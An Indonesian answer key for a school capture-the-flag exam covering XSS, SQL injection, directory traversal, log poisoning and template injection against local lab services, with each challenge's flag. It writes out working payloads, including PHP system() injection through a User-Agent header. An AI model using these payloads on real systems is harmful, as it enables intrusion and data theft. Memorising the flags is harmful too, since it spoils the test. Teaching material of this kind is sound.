# Kunci Jawaban Challenge UKL 2025 TKJ CTF

Dokumen ini berisi panduan dan kunci jawaban untuk semua challenge dalam UKL 2025 TKJ CTF.

## Daftar Isi
1. [XSS (Cross-Site Scripting)](#xss-cross-site-scripting)
2. [SQL Injection)](#sql-injection)
3. [File Inclusion)](#file-inclusion)

---

## XSS (Cross-Site Scripting)

### 1. Reflected XSS (Port 8001)
- **Deskripsi**: Kerentanan XSS yang inputnya langsung diproses dan ditampilkan ke pengguna tanpa sanitasi.
- **Cara Eksploitasi**:
  - Cari form pencarian atau input yang langsung ditampilkan di halaman
  - Gunakan payload: `<script>alert('XSS')</script>`
  - Atau: `<img src=x onerror=alert('XSS')>`
- **Flag**: `UKL2025TKJ{refl3ct3d_1s_e4sy_r1ght?}`

### 2. Stored XSS (Port 8002)
- **Deskripsi**: Kerentanan XSS yang menyimpan input pengguna dan kemudian menampilkannya ke pengguna lain.
- **Cara Eksploitasi**:
  - Isi form komentar dengan payload XSS: `<script>alert('XSS')</script>`
  - Tunggu admin bot mengunjungi halaman (ini akan mengeksekusi payload Anda)
  - Atau gunakan payload yang akan mengeksekusi saat halaman dimuat normal
- **Flag**: `UKL2025TKJ{st0r3d_x55_1s_m0r3_d4ng3r0us}`

### 3. DOM-based XSS (Port 8003)
- **Deskripsi**: Kerentanan XSS yang terjadi di sisi klien melalui manipulasi DOM.
- **Cara Eksploitasi**:
  - Gunakan parameter hash di URL: `http://localhost:8003/#<script>alert('XSS')</script>`
  - Atau: `http://localhost:8003/#<img src=x onerror=alert('XSS')>`
- **Flag**: `UKL2025TKJ{d0m_x55_1s_cl13nt_s1d3}`

### 4. XSS Filter Bypass (Port 8004)
- **Deskripsi**: XSS dengan filter blackist yang bisa dibypass.
- **Cara Eksploitasi**:
  - Gunakan bypass terhadap filter seperti: `<scRipt>alert('XSS')</scRipt>` (case insensitive)
  - Atau: `<svg onload=alert('XSS')>`
  - Atau: `"><script>alert('XSS')</script>`
- **Flag**: `UKL2025TKJ{byp4ss_bl4ckl1st_1s_fun}`

---

## SQL Injection

### 1. Login Bypass SQLi (Port 8005)
- **Deskripsi**: Melewati proses login tanpa tahu credential yang benar.
- **Cara Eksploitasi**:
  - Username: `admin' OR '1'='1' --`
  - Password: Bebas
- **Flag**: `UKL2025TKJ{l0g1n_byp4ss_5ql1}`

### 2. Error-based SQLi (Port 8006)
- **Deskripsi**: Eksploitasi SQL injection yang menampilkan error database.
- **Cara Eksploitasi**:
  - Gunakan payload union: `1 UNION SELECT 1,2,3`
  - Temukan kolom yang bisa ditampilkan
  - Ekstrak informasi: `1 UNION SELECT 1,flag,3 FROM flag`
- **Flag**: `UKL2025TKJ{3rr0r_b4s3d_1nj3ct10n}`

### 3. Blind SQLi (Port 8007)
- **Deskripsi**: Eksploitasi SQL injection tanpa output langsung.
- **Cara Eksploitasi**:
  - Gunakan teknik boolean: `1 AND (SELECT SUBSTRING(info,1,1) FROM secret_flag)='U'`
  - Ekstrak karakter per karakter: `1 AND ASCII(SUBSTRING((SELECT info FROM secret_flag LIMIT 1),1,1))=85`
- **Flag**: `UKL2025TKJ{bl1nd_5ql1_0r4cl3}`

### 4. Union-based SQLi (Port 8008)
- **Deskripsi**: Eksploitasi SQL injection menggunakan perintah UNION.
- **Cara Eksploitasi**:
  - Cek jumlah kolom: `999 UNION SELECT 1,2,3--`
  - Ekstrak data: `999 UNION SELECT 1,secret,3 FROM flag--`
- **Flag**: `UKL25TKJ{un10n_53l3ct_3xtr4ct10n}`

---

## File Inclusion

### 1. Directory Traversal (Port 8009)
- **Deskripsi**: Mengakses file di luar direktori web root.
- **Cara Eksploitasi**:
  - Gunakan traversal: `../../../flag.txt`
  - Atau: `....//....//....//flag.txt` untuk bypass filter
- **Flag**: `UKL2025TKJ{d1r3ct0ry_tr4v3rs4l_4tt4ck}`

### 2. Log Poisoning (Port 8010)
- **Deskripsi**: Menyisipkan payload ke log file lalu mengaksesnya melalui Local File Inclusion.
- **Cara Eksploitasi**:
  - Sisipkan payload PHP ke log lewat header: `curl -H "User-Agent: <?php system('cat /var/www/html/admin/flag.txt'); ?>" http://localhost:8010/`
  - Akses log melalui admin panel
- **Flag**: `UKL2025TKJ{l0g_p01s0n1ng_2_lf1}`

### 3. Server-Side Template Injection (SSTI) (Port 8011)
- **Deskripsi**: Eksploitasi template engine untuk eksekusi kode.
- **Cara Eksploitasi**:
  - Gunakan ekspresi template di input: `${7*7}` (untuk testing)
  - Eksekusi perintah: `${system('cat /var/www/html/flag.txt')}`
- **Flag**: `UKL2025TKJ{t3mpl4t3_1nj3ct10n_rce}`

### 4. Directory Traversal Bypass (Port 8012)
- **Deskripsi**: Directory traversal dengan filter blacklist.
- **Cara Eksploitasi**:
  - Bypass filter dengan encoding: `....//....//....//secrets/flag.txt`
  - Atau URL encoding: `%2e%2e%2f%2e%2e%2f%2e%2e%2fsecrets/flag.txt`
- **Flag**: `UKL2025TKJ{tr4v3rs4l_bl4ckl1st_byp4ss}`

---

## Tips Tambahan

### Untuk XSS
- Selalu uji payload dasar dulu seperti `<script>alert(1)</script>`
- Coba bypass filter dengan berbagai teknik: case insensitive, encoding, dll
- Gunakan tools seperti Burp Suite untuk membantu testing

### Untuk SQL Injection
- Gunakan tools seperti sqlmap untuk automation
- Selalu awali dengan mencari jumlah kolom yang benar
- Gunakan UNION SELECT untuk mengekstrak data

### Untuk File Inclusion
- Uji berbagai teknik traversal: `../`, `..%2f`, `....//`, dll
- Perhatikan filter blacklist dan cari teknik bypass
- Untuk log poisoning, perlu kombinasi RFI/LFI dengan log access

---

## Catatan Penting
- Semua flag mengikuti format: `UKL2025TKJ{...}`
- Gunakan tools pendukung untuk mempercepat proses eksploitasi
- Jika menemukan halaman yang menampilkan source code, pelajari dengan seksama
- Perhatikan komentar dalam source code untuk hints tambahan